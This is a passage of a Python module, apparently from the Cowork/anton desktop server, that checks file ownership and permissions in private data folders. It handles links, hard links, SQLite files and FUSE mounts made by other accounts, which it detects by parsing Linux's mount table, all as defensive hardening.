        _FOLDERS_THAT_RECORD_OWNERS.add(identity)
    return records_none


def _make_owner_only(folder: PinnedDir, *, path: Path, mode: int = 0o700) -> bool:
    """Set the open folder's mode to ``mode``, an owner-only mode, or warn once that its filesystem keeps no modes.

    Only EPERM, ENOTSUP, EOPNOTSUPP and ENOSYS, or a change the read-back
    doesn't show, mean the filesystem keeps no modes. Any other error raises
    the OSError, which each caller turns into a refusal that names the folder
    (_private_child, _close_for_the_walk). Returns whether the folder now has
    ``mode``.
    """
    try:
        os.fchmod(folder.fd, mode)
    except OSError as exc:
        if exc.errno not in _MODES_NOT_KEPT_ERRNOS:
            raise
        _warn_modes_not_kept(path, errno.errorcode[exc.errno])
        return False
    if stat.S_IMODE(os.fstat(folder.fd).st_mode) != mode:
        _warn_modes_not_kept(path, "mode_not_kept")
        return False
    return True


def _is_link(st: os.stat_result) -> bool:
    """Whether an lstat result is a symbolic link, or a Windows junction or other name surrogate."""
    return stat.S_ISLNK(st.st_mode) or bool(getattr(st, "st_reparse_tag", 0) & _NAME_SURROGATE)


def _check_memory_entries(memory: _Protected) -> None:
    """Check each entry in .anton/memory, and in its ``topics`` folder when that is a real folder."""
    with dir_scandir(memory.folder) as entries:
        names = sorted(entry.name for entry in entries)
    _check_entries(
        memory.folder, names, relative=".anton/memory", owners_kept=memory.owners_kept, modes_kept=memory.modes_kept
    )
    try:
        topics_stat = dir_lstat(memory.folder, "topics")
    except FileNotFoundError:
        return
    if _is_link(topics_stat) or not stat.S_ISDIR(topics_stat.st_mode):
        return
    topics = open_pinned_child(memory.folder, "topics")
    try:
        with dir_scandir(topics) as entries:
            names = sorted(entry.name for entry in entries)
        _check_entries(
            topics, names, relative=".anton/memory/topics", owners_kept=memory.owners_kept, modes_kept=memory.modes_kept
        )
    finally:
        topics.close()


def _check_entries(
    folder: PinnedDir, names: Iterable[str], *, relative: str, owners_kept: bool, modes_kept: bool
) -> None:
    """Check each of ``names`` in ``folder`` that exists, before the server or anton uses it.

    An entry another account owns is refused. A link is used only when both
    the link and what it points to are the user's, so a user's own
    ``anton.md`` linked to ``../AGENTS.md`` keeps working. A file of the user's
    with a second name is rewritten as a single-name file (_cut_second_name),
    unless only the user can have made that name (_is_own_hard_link). Where the
    filesystem records no owners, only that last rule applies.
    """
    for name in names:
        try:
            seen = dir_lstat(folder, name)
        except FileNotFoundError:
            continue
        entry = f"{relative}/{name}"
        if owners_kept and not _owned_by_user(folder, name, follow=False, relative=entry):
            raise PrivateFolderRefused(_belongs_to_another_account(entry), reason="another_account")
        if _is_link(seen):
            if owners_kept and not _owned_by_user(folder, name, follow=True, relative=entry):
                raise PrivateFolderRefused(
                    _links_outside_the_account(entry), reason="link_outside_the_account"
                )
            continue
        if stat.S_ISREG(seen.st_mode) and seen.st_nlink > 1 and not _is_own_hard_link(seen):
            _cut_second_name(folder, name, seen=seen, relative=entry, modes_kept=modes_kept)


def _owned_by_user(folder: PinnedDir, name: str, *, follow: bool, relative: str) -> bool:
    """Whether the entry ``name`` in ``folder``, or with ``follow`` what it links to, is the user's.

    False, too, for a link to nothing, to a place this process can't reach,
    through a file, in a loop or past the longest name the system takes: none
    of them is a file the user is known to own. ``relative`` names the entry
    relative to the project, for a refusal on Windows.
    """
    if os.name == "nt":
        return _windows_owned_by_user(folder.path / name, follow=follow, relative=relative)
    try:
        st = dir_stat(folder, name, follow_symlinks=follow)
    except (FileNotFoundError, PermissionError):
        return False
    except OSError as exc:
        if exc.errno in (errno.ELOOP, errno.ENOTDIR, errno.ENAMETOOLONG):
            return False
        raise
    return st.st_uid == os.geteuid()


def _is_own_hard_link(st: os.stat_result) -> bool:
    """Whether only the user can have given this file its second name.

    On Linux with ``protected_hardlinks`` on, another account can link only a
    file it can write, so a file no other account can write has only names the
    user made. Such a file keeps its mode and its names. cowork's
    ``isOwnHardLink`` is the same rule.
    """
    return not st.st_mode & (stat.S_IWGRP | stat.S_IWOTH) and _hard_links_protected()


@functools.cache
def _hard_links_protected() -> bool:
    """Whether the kernel refuses a hard link to a file the linking account can't write.

    True on Linux with ``fs.protected_hardlinks`` on, and False elsewhere,
    where the setting doesn't exist.
    """
    try:
        return Path("/proc/sys/fs/protected_hardlinks").read_text(encoding="ascii").strip() == "1"
    except OSError:
        return False


def is_the_users_file(path: Path) -> bool:
    """Whether ``path`` names a file of the user's own: a regular file the user owns, or a link the user owns to one.

    The owners are the private folder's: on POSIX this process's account, on
    Windows the user, Administrators or SYSTEM. Where the filesystem records
    no owner, every file reports one foreign owner, so every file there counts
    as the user's (_entry_is_the_users). False for a missing file, a link to
    nothing, anything but a regular file, and a file whose owner can't be read.
    """
    return the_users_own_file(path) is not None


def the_users_own_file(path: Path) -> os.stat_result | None:
    """The stat of the regular file ``path`` names when is_the_users_file says it is the user's own, through a link at the name; None when it isn't.

    A reader that must read the very file it judged passes this stat to
    read_the_judged_file.
    """
    looked = _look_at_the_users_own_file(path, others_fuse=frozenset())
    return None if looked is None else looked.seen


def read_the_judged_file(path: Path, *, judged: os.stat_result) -> bytes | None:
    """The bytes of the file at ``path``, opened through a link at the name as its check followed it, when the opened file is ``judged``, the one that check judged (_opened_is_the_judged_file); None when another file took the name.

    For a reader that checks a file by its name (the_users_own_file) and
    reads it once, such as the server's master key: another account that
    can still write the file's folder, as an older build left it, could
    rename its own file over the name between the check and a read by name.
    An error opening or reading the file raises, as a read by name raises it.
    """
    fd = open_fd(path, os.O_RDONLY | O_NONBLOCK)
    with os.fdopen(fd, "rb") as stream:
        return stream.read() if _opened_is_the_judged_file(fd, path, judged=judged) else None


def _look_at_the_users_own_file(path: Path, *, others_fuse: frozenset[int]) -> _JudgedFile | None:
    """THE_USERS, with the file it judged and the devices it met, when the file at ``path`` is the user's own (is_the_users_file); OTHERS_FUSE when the folder it holds open or the entry at the name is on one of ``others_fuse``; None otherwise.

    ``others_fuse`` are the devices of the FUSE mounts another account made,
    by the mount table read before the look (_others_fuse_devices). The
    devices are the kernel's, which no filesystem's program can change, and
    they are compared before the look asks anything else of the entry, so
    the owner probe (_records_no_owner) is never made on a mount the table
    lists, even one whose program refuses a look at its folder by path
    (_on_others_fuse).
    """
    try:
        with pinned_dir(path.parent) as folder:
            met = _devices_met(folder)
            if met & others_fuse:
                return _JudgedFile(UsersFile.OTHERS_FUSE)
            seen = dir_lstat(folder, path.name)
            met |= {seen.st_dev}
            if met & others_fuse:
                return _JudgedFile(UsersFile.OTHERS_FUSE)
            judged = _the_users_entry(folder, path.name, seen=seen)
    except OSError:
        return None
    return None if judged is None else _JudgedFile(UsersFile.THE_USERS, judged, met | {judged.st_dev})


def _devices_met(folder: PinnedDir, *seen: os.stat_result) -> frozenset[int]:
    """The devices of the open ``folder``, on POSIX, and of each of ``seen``, as the kernel gives them (_others_fuse_finding)."""
    held = () if folder.fd is None else (os.fstat(folder.fd).st_dev,)
    return frozenset((*held, *(st.st_dev for st in seen)))


def is_the_users_link_to_nothing(path: Path) -> bool:
    """Whether ``path`` names a link of the user's own, by its own owner, that leads to nothing: a missing target, a loop, or a path through a file.

    The owners are the private folder's, as check_sqlite_file reads them
    (_sqlite_entry_is_the_users). False for anything else, and for an entry
    whose owner can't be read.
    """
    try:
        with pinned_dir(path.parent) as folder:
            seen = dir_lstat(folder, path.name)
            if not _is_link(seen) or not _sqlite_entry_is_the_users(folder, path, seen=seen, link=False):
                return False
            try:
                dir_stat(folder, path.name, follow_symlinks=True)
            except OSError as exc:
                return exc.errno in _LINK_TO_NOTHING_ERRNOS
            return False
    except OSError:
        return False


class SqliteFileCheck(StrEnum):
    """What check_sqlite_file found at a SQLite file's name, and whether it removed it."""

    #: Nothing is there, or the user's own regular file, or the user's own link to one.
    KEPT = "kept"
    #: Another account's file or link, or the user's link to another account's file, left in place.
    NOT_THE_USERS = "not_the_users"
    #: The user's own link to nothing (a missing target, a loop, or a path through a file), left in place.
    LINK_TO_NOTHING = "link_to_nothing"
    REMOVED_NOT_THE_USERS = "removed_not_the_users"
    REMOVED_LINK_TO_NOTHING = "removed_link_to_nothing"


#: The errors a followed link gives when it leads to nothing: a missing
#: target (ENOENT; Windows' file- and path-not-found map to it), a loop, or a
#: path through a file.
_LINK_TO_NOTHING_ERRNOS = frozenset({errno.ENOENT, errno.ELOOP, errno.ENOTDIR})


def check_sqlite_file(
    path: Path, *, remove_foreign: bool = False, remove_link_to_nothing: bool = False
) -> SqliteFileCheck:
    """Check the SQLite database file or companion at ``path`` on the desktop, and remove it when asked.

    The entry's own owner decides first, read without following a link, so
    another account's file or link is NOT_THE_USERS whatever a link points to,
    one to nothing included. Only the user's own link is then followed: a link
    to nothing is LINK_TO_NOTHING, and a link to another account's file is
    NOT_THE_USERS. With ``remove_foreign`` a NOT_THE_USERS entry is removed,
    and with ``remove_link_to_nothing`` a LINK_TO_NOTHING one is
    (_remove_checked_sqlite_file); the result then says so. The owners are
    the private folder's (_records_no_owner on POSIX,
    _windows_file_is_the_users on Windows). Any other failure while reading
    the entry, its target or an owner raises PrivateFolderRefused with reason
    ``unreadable`` and removes nothing, so SQLite never replays a recovery
    file nobody checked and startup never discards one it might need.
    """
    try:
        with ExitStack() as held:
            try:
                folder = held.enter_context(pinned_dir(path.parent))
                seen = dir_lstat(folder, path.name)
            except FileNotFoundError:
                return SqliteFileCheck.KEPT
            link = _is_link(seen)
            if not link and not stat.S_ISREG(seen.st_mode):
                raise OSError(errno.EINVAL, "expected a regular database file")
            if not _sqlite_entry_is_the_users(folder, path, seen=seen, link=False):
                return _remove_checked_sqlite_file(
                    folder, path, seen=seen, remove=remove_foreign, found=SqliteFileCheck.NOT_THE_USERS
                )
            if not link:
                return SqliteFileCheck.KEPT
            try:
                target = dir_stat(folder, path.name, follow_symlinks=True)
            except OSError as exc:
                if exc.errno not in _LINK_TO_NOTHING_ERRNOS:
                    raise
                return _remove_checked_sqlite_file(
                    folder, path, seen=seen, remove=remove_link_to_nothing, found=SqliteFileCheck.LINK_TO_NOTHING
                )
            if not stat.S_ISREG(target.st_mode):
                raise OSError(errno.EINVAL, "expected a regular database file")
            if not _sqlite_entry_is_the_users(folder, path, seen=target, link=True):
                return _remove_checked_sqlite_file(
                    folder, path, seen=seen, remove=remove_foreign, found=SqliteFileCheck.NOT_THE_USERS
                )
            return SqliteFileCheck.KEPT
    except PrivateFolderRefused:
        raise
    except OSError as exc:
        raise PrivateFolderRefused(
            f"Cowork couldn't verify {shown_from_home(path)} ({exc}). Check its ownership and restart Cowork.",
            reason="unreadable",
        ) from exc


def _sqlite_entry_is_the_users(folder: PinnedDir, path: Path, *, seen: os.stat_result, link: bool) -> bool:
    """Whether the SQLite entry at ``path`` is the user's: its own owner, or with ``link`` its target's too.

    ``seen`` is the entry's lstat, or with ``link`` its target's stat. Where
    the filesystem records no owner, every entry counts as the user's. An
    owner or probe that can't be read raises OSError (``strict``).
    """
    if os.name == "nt":
        return _windows_file_is_the_users(path, link=link, strict=True)
    return seen.st_uid == os.geteuid() or _records_no_owner(folder, strict=True)


def _remove_checked_sqlite_file(
    folder: PinnedDir, path: Path, *, seen: os.stat_result, remove: bool, found: SqliteFileCheck
) -> SqliteFileCheck:
    """Remove the entry ``seen`` at ``path`` when ``remove``, and return ``found`` or its REMOVED_ value.

    The name must still hold the entry that was checked, the same file with
    the same change time, or the removal stops (EBUSY) rather than remove
    something nobody checked. A removal that fails raises
    PrivateFolderRefused, whose reason names what was found there:
    ``link_to_nothing`` for the user's own link to nothing, and
    ``another_account`` for another account's entry.
    """
    if not remove:
        return found
    current = dir_lstat(folder, path.name)
    if not seen.st_ino or not os.path.samestat(seen, current) or seen.st_ctime_ns != current.st_ctime_ns:
        raise OSError(errno.EBUSY, "the database file changed during verification")
    try:
        dir_unlink(folder, path.name)
    except OSError as exc:
        raise PrivateFolderRefused(
            f"Cowork couldn't remove {shown_from_home(path)} ({exc}). Check its permissions and restart Cowork.",
            reason="link_to_nothing" if found is SqliteFileCheck.LINK_TO_NOTHING else "another_account",
        ) from exc
    if found is SqliteFileCheck.LINK_TO_NOTHING:
        return SqliteFileCheck.REMOVED_LINK_TO_NOTHING
    return SqliteFileCheck.REMOVED_NOT_THE_USERS


class UsersFile(StrEnum):
    """Whether a file the server reads by name in a folder from before the upgrade counts as the user's (check_the_users_file)."""

    #: The user's own file (is_the_users_file), or, in ``~/.anton``, one root
    #: made there that the user can use (_roots_file_in_the_anton_home).
    THE_USERS = "the_users"
    #: In ``~/.anton``, a file root made there that the user can't read, or
    #: a link root or an administrator made there to an entry the user can't
    #: read or reach, to nothing, to a folder, or to one that is neither a
    #: file nor a folder, as running anton with sudo can leave one. It is
    #: left unread.
    ROOTS_UNREADABLE = "roots_unreadable"
    #: In ``~/.anton``, a file root made there, or a file a link root or an
    #: administrator made there leads to, that root or an administrator owns
    #: and whose group or others can write it. Another account may have
    #: written it, so it is left unread.
    ROOTS_WRITABLE = "roots_writable"
    #: In ``~/.anton``, a link root or an administrator made there that leads
    #: through a folder another account can write, or to an entry another
    #: account owns. It is left unread.
    ROOTS_LINK_REFUSED = "roots_link_refused"
    #: In a ``~/.anton`` the user owns, a link root or an administrator made
    #: there whose resolution failed for a reason another try may not meet,
    #: such as EIO, EMFILE or ENAMETOOLONG. It is left unread.
    UNCHECKED = "unchecked"
    #: In a ``~/.anton`` root owns, as running anton with sudo before
    #: ``~/.anton`` existed leaves it, root's entry with one name that the
    #: other ROOTS_ values don't name: root's regular file its group or
    #: others can write is ROOTS_WRITABLE, and root's link there is judged by
    #: where it leads, so one that leads to such a file is ROOTS_WRITABLE and
    #: one that leads through a folder another account can write, or to
    #: another account's entry, is ROOTS_LINK_REFUSED; one whose resolution
    #: failed is ROOTS_ANTON_HOME too. So is any name in such a ``~/.anton``
    #: the user can't search, as anton makes it 0700, where nothing shows
    #: what the name holds or whether anything is there, so the warning names
    #: the ``~/.anton`` root owns, not the entry's owner. The user can't remove
    #: an entry from root's folder. The warning asks an administrator to
    #: verify the affected entry and every name it has before any repair.
    ROOTS_ANTON_HOME = "roots_anton_home"
    #: On macOS and Linux, a name in a folder the user may not search or
    #: list, other than a ``~/.anton`` root owns (ROOTS_ANTON_HOME), so
    #: nothing shows whose entry it is. It is left unread. Root's rules,
    #: which ask whether the user can search the folder, don't apply on
    #: Windows, so there such a name is NOT_THE_USERS unless its owner can be
    #: read as the user's.
    UNSEARCHABLE_FOLDER = "unsearchable_folder"
    #: A file or a link root or an administrator owns that has another name,
    #: which another account may have made, as any account can on macOS in a
    #: folder it can write, except root's file in ``~/.anton`` whose other
    #: name only the user can have made (_is_own_hard_link). A change of its
    #: owner would change it at every name. Only the unsafe name should be removed.
    OTHER_NAME = "other_name"
    #: Another entry root or an administrator owns: one outside ``~/.anton``,
    #: such as root's ``.env`` in the Cowork home; an administrator's entry
    #: in a ``~/.anton`` the user or root owns; root's or an administrator's
    #: entry in a ``~/.anton`` another account owns, or one in a
    #: ``~/.anton`` the user owns that is neither root's regular file nor
    #: a link. The warning asks for a targeted repair.
    ADMINISTRATORS = "administrators"
    #: Anything else, such as another account's file, or a link to one.
    NOT_THE_USERS = "not_the_users"
    #: On Linux, a file whose folder or own name is on a FUSE mount another
    #: account made, or a link to a file on one, or any other file a look
    #: reached through one (_judge_the_users_file). That account's program
    #: reports whatever owner and mode it likes, so no owner check holds
    #: there. It is left unread, whoever it says owns it.
    OTHERS_FUSE = "others_fuse"
    #: On Linux, a file whose mount the server couldn't check against the
    #: mount table, for an error another try may not meet, such as EMFILE
    #: reading the table (_others_fuse_devices) or EIO looking at the file's
    #: folder by path (_on_others_fuse), or whose own mount, or its opened
    #: file's, the table doesn't list (_opened_files_mount). It is left
    #: unread.
    MOUNT_UNCHECKED = "mount_unchecked"


#: A legacy home can itself be a link or contain mounts or hard links.
#: A recursive ownership change could affect unrelated data.
ROOTS_ANTON_HOME_FIX = (
    "Ask an administrator to verify the folder, this entry and all its names. "
    "Have them repair only the affected entry. For an unsafe link, have them "
    "remove just the link and leave its target unchanged."
)
OTHER_NAME_FIX = (
    "Don't change its owner. That would affect every name. Ask an administrator "
    "to verify all its names and remove only this name if it is unsafe."
)


def check_the_users_file(path: Path) -> UsersFile:
    """Whether the existing file at ``path`` counts as the user's, for a reader of a folder from before the upgrade.

    It does when it is the user's own (is_the_users_file). In ``~/.anton`` on
    macOS and Linux, a file root made there, or a link root or an
    administrator made there, counts too when the user can use what it
    holds, and the other ROOTS_ values say why one is left unread
    (_roots_file_in_the_anton_home), as anton's own checks of ``~/.anton``
    take them. Root's or an administrator's other entries are OTHER_NAME
    or ADMINISTRATORS, and every other file is NOT_THE_USERS. A name in a
    folder the user may not search or list is ROOTS_ANTON_HOME in a
    ``~/.anton`` root owns and UNSEARCHABLE_FOLDER anywhere else, on macOS
    and Linux. Root's rules, which ask whether the user can search the
    folder, don't apply on Windows, so there such a name is the user's when
    its owner can be read as the user's, and NOT_THE_USERS otherwise. On
    Linux, a file on a FUSE mount another account made, or a link to one,
    or a link in a folder on one, is OTHERS_FUSE, whatever owner it reports,
    by the mount table read before and after the check looks at the file
    and by the devices that look met, and one whose mount couldn't be
    checked is MOUNT_UNCHECKED (_judge_the_users_file).
    """
    return _judge_the_users_file(path).found


def check_the_named_file(path: Path) -> UsersFile | None:
    """check_the_users_file's finding for whatever ``path`` names; None when no file is there.

    A name the user may not look up, in a folder the user can't search, is
    there (_anything_at), so a reader that leaves a missing file in place,
    such as a settings chain, leaves out such a name with its finding,
    instead of reading on to a raised PermissionError. The user's own link
    to nothing is no file there (_the_users_link_to_nothing).
    """
    if not _anything_at(path):
        return None
    found = check_the_users_file(path)
    return None if _the_users_link_to_nothing(path, found=found) else found


def _the_users_link_to_nothing(path: Path, *, found: UsersFile) -> bool:
    """Whether the entry at ``path``, which check_the_users_file found as ``found``, is the user's own link to nothing (is_the_users_link_to_nothing).

    pydantic-settings and anton pass over a link to nothing, such as one to
    a file on a disk that isn't connected, and read its file once it is
    there, so the server's readers take it for a missing file, and judge the
    file it leads to once it is there. Only a NOT_THE_USERS finding can be
    one, so no other finding costs a second look at the name.
    """
    return found is UsersFile.NOT_THE_USERS and is_the_users_link_to_nothing(path)


def _anything_at(path: Path) -> bool:
    """Whether ``path`` names an entry, or a name the user may not look up in its folder; False when nothing is there.

    ``os.path.lexists`` answers False for both, since an lstat in a folder
    the user can't search fails with EACCES, such as in a ``~/.anton`` root
    owns, which anton makes 0700. A reader by name, such as
    ``Path.is_file``, raises PermissionError there.
    """
    try:
        os.lstat(path)
    except PermissionError:
        return True
    except (FileNotFoundError, NotADirectoryError):
        return False
    return True


class _JudgedFile(NamedTuple):
    """What check_the_users_file found at a file's name, with the file it judged."""

    found: UsersFile
    #: The stat of the regular file judged as the user's, through a link at
    #: the name when it is one, so a read can tell that file from one put at
    #: the name after the check (read_settings_file); None unless ``found``
    #: is THE_USERS.
    seen: os.stat_result | None = None
    #: The devices of every folder and entry the look met on its way to that
    #: file, that file's included (_devices_met), so the check can tell that
    #: none is on a FUSE mount another account made (_others_fuse_finding);
    #: empty unless ``found`` is THE_USERS.
    met: frozenset[int] = frozenset()


def _judge_the_users_file(path: Path) -> _JudgedFile:
    """check_the_users_file's finding for the existing file at ``path``, with the stat of the file it judged.

    On Linux, a file on a FUSE mount another account made is OTHERS_FUSE
    (_others_fuse_finding), by the mount table read twice. The first read
    comes before the check looks at the file. The look holds the file's
    folder open and compares the folder's device and the name's own device
    with that read before it asks anything else, so it makes no owner probe
    (_records_no_owner) on a mount the table already lists, whose program
    would answer it (_look_at_the_users_own_file). The second read comes
    after the look, as anton reads its table after its lstat. Every device
    the look met on its way to the file it judged as the user's, the folder
    it held, the entry at the name and the file a link leads to among them,
    is compared with both reads. So a mount another account made before or
    while the check looked counts whatever that account's program answers,
    even when it refuses a look at its folder by path, and a link it serves
    to whichever file it likes counts too. A reader then opens only the
    file the look judged, on the same device (_opened_is_the_judged_file),
    and finds the opened file's own mount in a table read after the open
    (_opened_files_mount).
    """
    try:
        listed = _others_fuse_devices()
    except OSError:
        return _JudgedFile(UsersFile.MOUNT_UNCHECKED)
    before = _others_fuse_finding(path, listed)
    if before is not None:
        return _JudgedFile(before)
    judged = _look_at_the_users_own_file(path, others_fuse=listed)
    if judged is None:
        judged = _roots_file_in_the_anton_home(path)
    elif judged.found is UsersFile.OTHERS_FUSE:
        return judged
    try:
        listed |= _others_fuse_devices()
    except OSError:
        return _JudgedFile(UsersFile.MOUNT_UNCHECKED)
    after = _others_fuse_finding(path, listed, met=judged.met)
    return judged if after is None else _JudgedFile(after)


def _others_fuse_finding(path: Path, listed: frozenset[int], *, met: frozenset[int] = frozenset()) -> UsersFile | None:
    """OTHERS_FUSE when the file at ``path`` is on one of ``listed``, the devices of the FUSE mounts another account made; MOUNT_UNCHECKED when that can't be checked; None otherwise.

    The file is on one when one of ``met``, the devices a look at the file
    met (_JudgedFile.met), is, or when its folder or its own name is, by a
    look at each by path (_on_others_fuse), which picks the reason for a
    file the look didn't take as the user's. While ``listed`` is empty,
    None at once, with nothing looked up. An error looking at the folder or
    the name gives MOUNT_UNCHECKED.
    """
    if not listed:
        return None
    if met & listed:
        return UsersFile.OTHERS_FUSE
    try:
        return _on_others_fuse(path, listed)
    except OSError:
        return UsersFile.MOUNT_UNCHECKED


#: Linux's mount table for this process (_read_mount_table).
_MOUNT_TABLE = "/proc/self/mountinfo"

#: The errors that show nothing is at a name to look at when _on_others_fuse
#: looks at it by path: the rest of the check then finds what is there. A
#: FUSE program can answer a look with any of them, so they only leave the
#: reason to the rest of the check: a file it takes as the user's is judged
#: by the devices its own look met (_JudgedFile.met). Any other error,
#: other than _LOOK_REFUSED, raises.
_NOTHING_TO_LOOK_AT = frozenset({errno.ENOENT, errno.ENOTDIR, errno.ELOOP})

#: The errors that say the user may not look at a name by path
#: (_on_others_fuse): a folder on the way the user may not search, or a
#: FUSE program that refuses every look at its own top, which it can do
#: while what it serves there stays readable to a look it answers. The
#: name's own mount is then found by its mount ID, which the kernel gives
#: (_names_own_mount).
_LOOK_REFUSED = frozenset({errno.EACCES, errno.EPERM})

#: The flags that open an entry only to name it: with ``O_PATH`` on Linux,
#: which reads nothing, needs no read permission and sends no open to the
#: entry's filesystem, else read-only. Neither follows a link at the name
#: nor waits on a FIFO.
_OPEN_TO_NAME = (O_PATH or os.O_RDONLY) | O_NOFOLLOW | O_NONBLOCK


class _MountLine(NamedTuple):
    """One line of Linux's mount table (_parse_mount_table)."""

    #: The device each file on the mount reports as its ``st_dev``.
    device: int
    #: Its filesystem type, such as ``ext4`` or ``fuse.sshfs``.
    fs_type: str
    #: Its superblock options, such as ``user_id=1001`` for a FUSE mount.
    super_options: tuple[str, ...]
    #: Where it is mounted, as the kernel resolves that path, with the
    #: table's octal escapes undone (_unescaped_mount_path).
    mount_point: str


def _mount_table_text() -> str | None:
    """The text of Linux's mount table for this process, as the kernel wrote it; None off Linux, without a look.

    Any error reading it raises, a missing /proc included, so the start
    gate fails closed wherever it can't read the table (read_the_start_gate).
    ``newline=""`` keeps each carriage return as it is. Text mode's default
    reads a carriage return as a newline, and the kernel writes one as it is
    in a mount's top, its source and its type, so a carriage return in a
    name another account chose for its mount would end that mount's line
    there, before _mount_table_lines splits the text at newlines alone, and
    the line would lose its filesystem type or its owner. anton's
    ``_mount_table_text`` reads the table the same way.
    """
    if not sys.platform.startswith("linux"):
        return None
    with open(_MOUNT_TABLE, encoding="utf-8", errors="surrogateescape", newline="") as table:
        return table.read()


def _read_mount_table() -> str:
    """The text of Linux's mount table for this process; empty off Linux, without a look, and where there is no /proc.

    Any other error reading it, such as EMFILE, raises: an empty answer
    would read a file on another account's FUSE mount unchecked.
    """
    try:
        return _mount_table_text() or ""
    except FileNotFoundError:
        return ""


#: An octal escape in a path of Linux's mount table, which writes a space, a
#: tab, a newline and a backslash in a path that way, such as ``\040``.
_MOUNT_TABLE_ESCAPE = re.compile(r"\\([0-7]{3})")


def _unescaped_mount_path(field: str) -> str:
    """The path a field of Linux's mount table holds, with its octal escapes undone."""
    return _MOUNT_TABLE_ESCAPE.sub(lambda escape: chr(int(escape.group(1), 8)), field)


def _parse_mount_table(text: str) -> list[_MountLine]:
    """The lines of ``text``, as Linux's ``/proc/self/mountinfo`` holds them, in order.

    Each line holds the mount ID, its parent's, the device as
    ``major:minor``, the root, the mount point, the mount options and
    optional fields, then ``-``, the filesystem type, the source and the
    superblock options. A path there holds no space, which the table writes
    as an octal escape (_unescaped_mount_path). A line without a device or a
    ``-`` is passed over.
    The kernel ends each line with a newline, and escapes a space, a tab, a
    newline and a backslash in a path but no other character, so the text
    is read with each carriage return kept (_mount_table_text) and split at
    newlines alone (_mount_table_lines).
    anton's ``_parse_mount_table`` and cowork's ``mountInfoLines`` read the
    same fields and split the same way.
    """
    lines: list[_MountLine] = []
    for line in _mount_table_lines(text):
        fields = line.split(" ")
        try:
            major, minor = (int(number) for number in fields[2].split(":"))
            separator = fields.index("-", 6)
        except (IndexError, ValueError):
            continue
        after = fields[separator + 1 :]
        lines.append(
            _MountLine(
                device=os.makedev(major, minor),
                fs_type=after[0] if after else "",
                super_options=tuple(after[2].split(",")) if len(after) > 2 else (),
                mount_point=_unescaped_mount_path(fields[4]),
            )
        )
    return lines


def _mount_table_lines(text: str) -> list[str]:
    """The lines of Linux's mount table ``text``, split at newlines alone.

    ``str.splitlines`` also ends a line at a carriage return, a form feed,
    Unicode's line and paragraph separators and more, any of which another
    account can put in the name of a folder it mounts its filesystem on,
    or in its mount's source or type, since the table writes them as they
    are. The line for that mount would then lose its filesystem type or its
    owner, and every reading of the table would miss it: the start gate's,
    the second line's devices and an opened file's own mount. The text keeps
    each carriage return the kernel wrote (_mount_table_text).
    """
    return text.split("\n")


def _is_fuse_of_another_account(mount: _MountLine) -> bool:
    """Whether ``mount`` is a FUSE mount another account made.

    fusermount lets any account that can write a folder or a file mount its
    own filesystem there, and the kernel records that account as the
    mount's ``user_id``. With ``user_allow_other`` in ``/etc/fuse.conf`` the
    user's processes then read what that account's program serves, with
    whatever owner and mode it reports, such as the user's own uid and 0600.
    Root's mount, an administrator's, who can act as root already
    (is_administrator), and the user's own are no other account's; a
    ``user_id`` that is no number is. The account directory is read only
    for a ``user_id`` that is neither the user's nor root's. The kernel
    takes no FUSE mount without a ``user_id`` and writes it for every one,
    so a FUSE line that names none is one the table's reading lost, and it
    counts as another account's: a gap in the reading never reads as the
    user's own mount. anton's ``_is_fuse_of_another_account`` and cowork's
    ``isFuseMountOfAnotherAccount`` take the same rule for a line that names
    its maker. The user is the effective uid here, as at every owner check
    in this module, since the files the server makes are that uid's, and a
    mount of the account that owns the data folders is the user's own.
    anton and cowork, which judge owners by the real uid, compare a maker
    with the real uid, and the two uids are one for every launch but a
    setuid one.
    """
    if not (mount.fs_type in ("fuse", "fuseblk") or mount.fs_type.startswith("fuse.")):
        return False
    maker = next((option.removeprefix("user_id=") for option in mount.super_options if option.startswith("user_id=")), None)
    if maker is None:
        return True
    if maker in (str(os.geteuid()), "0"):
        return False
    return not (maker.isascii() and maker.isdigit()) or not is_administrator(int(maker))


def _others_fuse_devices() -> frozenset[int]:
    """The devices of the FUSE mounts another account made (_is_fuse_of_another_account), by Linux's mount table read now.

    Read at each check, before and after it looks at the file
    (_judge_the_users_file), so a mount made after the start, or while the
    check looks, counts. Empty
    off Linux and where there is no /proc, and, while the table lists no
    such mount, empty at once, with no account read and nothing looked up.
    Every file on a FUSE mount reports the mount's own device, which the
    kernel gives, not the account's program, and so does a bind mount of
    it. Any other error reading the table raises (_read_mount_table). Only
    the lines whose filesystem type starts with ``fuse`` are parsed, since a
    settings object reads its files, and so this table, at each build.
    """
    return _others_fuse_devices_in(_read_mount_table())


def _others_fuse_devices_in(table: str) -> frozenset[int]:
    """_others_fuse_devices for the mount table ``table``, parsing only its FUSE lines."""
    return frozenset(mount.device for mount in _others_fuse_mounts_in(table))


def _others_fuse_mounts_in(table: str) -> list[_MountLine]:
    """The FUSE mounts another account made (_is_fuse_of_another_account), by the mount table ``table``, parsing only its FUSE lines."""
    fuse_lines = "\n".join(line for line in _mount_table_lines(table) if " - fuse" in line)
    return [mount for mount in _parse_mount_table(fuse_lines) if _is_fuse_of_another_account(mount)]


def _opened_files_mount(fd: int) -> UsersFile | None:
    """OTHERS_FUSE when Linux's mount table, read now, lists the mount of the file open as ``fd`` as a FUSE mount another account made; MOUNT_UNCHECKED when it lists no mount with that file's mount ID, holds that mount's line in a form it can't read, or can't be read; None otherwise.

    A checked read asks this after its open (read_checked_file). Another
    account can remove its mount after the check and make it again before
    the open, and the kernel may give the new mount the same device, whose
    program reports the same file number and owner, so the device check
    passes (_opened_is_the_judged_file). The opened file's own mount
    (_mount_id) is what the open reached, whenever it was made. A mount
    detached while the file stays open goes on serving the file but leaves
    the table, so an ID the table doesn't list doesn't count, and the
    kernel gives no other mount that ID while the file holds it. Where
    Linux gives no mount ID, the opened file's device is compared with the
    FUSE mounts another account made (_others_fuse_devices_in). A line for
    that ID that doesn't read as a line of the table, without a device or a
    ``-``, shows nothing about its mount either, so it counts as one that
    can't be checked. None off Linux and where there is no /proc, at once.
    """
    try:
        table = _read_mount_table()
        if not table:
            return None
        mount_id = _mount_id(fd)
        if mount_id is None:
            return UsersFile.OTHERS_FUSE if os.fstat(fd).st_dev in _others_fuse_devices_in(table) else None
        line = next((line for line in _mount_table_lines(table) if line.startswith(f"{mount_id} ")), None)
        if line is None:
            return UsersFile.MOUNT_UNCHECKED
        mounts = _parse_mount_table(line)
        if not mounts:
            return UsersFile.MOUNT_UNCHECKED
        if _is_fuse_of_another_account(mounts[0]):
            return UsersFile.OTHERS_FUSE
    except OSError:
        return UsersFile.MOUNT_UNCHECKED
    return None


